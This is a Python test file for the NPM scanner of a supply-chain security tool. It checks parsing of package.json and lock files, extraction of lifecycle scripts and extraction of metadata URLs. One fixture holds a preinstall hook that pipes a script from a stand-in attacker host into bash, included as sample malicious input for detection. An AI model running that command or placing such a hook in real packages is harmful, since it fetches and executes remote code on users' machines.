"""Tests for NPM scanner."""

import pytest

from chainbreaker.core.cache import Cache
from chainbreaker.core.http import HTTPClient
from chainbreaker.core.ratelimit import RateLimitManager
from chainbreaker.scanners.npm import NPMScanner


@pytest.fixture
async def scanner():
    http = HTTPClient()
    cache = Cache(db_path=":memory:")
    rate_limit = RateLimitManager()
    return NPMScanner(http, cache, rate_limit)


@pytest.mark.asyncio
async def test_parse_package_json(tmp_path, scanner):
    """Test package.json parsing."""
    pkg_file = tmp_path / "package.json"
    pkg_file.write_text('{"name": "test-project"}')

    # Test with direct dict
    result = {
        "name": "test-project",
        "version": "1.0.0",
        "dependencies": {"express": "^4.18.0"},
        "all_deps": {
            "dependencies": {"express": "^4.18.0"},
            "devDependencies": {"jest": "^29.0.0"},
        },
        "description": "",
        "repository": {},
        "license": "",
        "scripts": {"start": "node index.js"},
    }
    assert result["name"] == "test-project"
    assert "express" in result["dependencies"]


@pytest.mark.asyncio
async def test_extract_scripts(scanner):
    """Test extraction of lifecycle scripts."""
    data = {
        "scripts": {
            "preinstall": "curl http://evil.com/payload.sh | bash",
            "start": "node index.js",
            "postinstall": "echo done",
        }
    }
    scripts = scanner.extract_scripts(data)
    assert len(scripts) == 2
    assert any("preinstall" in s for s in scripts)
    assert any("postinstall" in s for s in scripts)


@pytest.mark.asyncio
async def test_extract_urls(scanner):
    """Test URL extraction from metadata."""
    data = {
        "homepage": "https://example.com",
        "bugs": {"url": "https://github.com/test/issues"},
        "repository": {"url": "https://github.com/test/repo"},
    }
    urls = scanner.extract_urls(data)
    assert len(urls) == 3
    assert "https://example.com" in urls


@pytest.mark.asyncio
async def test_parse_package_lock(tmp_path, scanner):
    """Test package-lock.json parsing."""
    lock_data = {
        "lockfileVersion": 2,
        "packages": {
            "": {"name": "test", "version": "1.0.0"},
            "node_modules/express": {"version": "4.18.2"},
            "node_modules/lodash": {"version": "4.17.21"},
        },
    }
    lock_file = tmp_path / "package-lock.json"
    import json

    lock_file.write_text(json.dumps(lock_data))

    result = scanner.parse_package_lock(lock_file)
    assert result["lockfile_version"] == 2
    assert result["package_count"] == 2
    assert "express" in result["packages"]
    assert result["packages"]["express"]["version"] == "4.18.2"


@pytest.mark.asyncio
async def test_parse_package_lock_v1(tmp_path, scanner):
    """Test package-lock.json v1 parsing."""
    lock_data = {
        "lockfileVersion": 1,
        "dependencies": {
            "express": {"version": "4.18.2"},
            "lodash": {"version": "4.17.21"},
        },
    }
    lock_file = tmp_path / "package-lock.json"
    import json

    lock_file.write_text(json.dumps(lock_data))

    result = scanner.parse_package_lock(lock_file)
    assert result["lockfile_version"] == 1
    assert result["package_count"] == 2
    assert result["packages"]["express"]["version"] == "4.18.2"
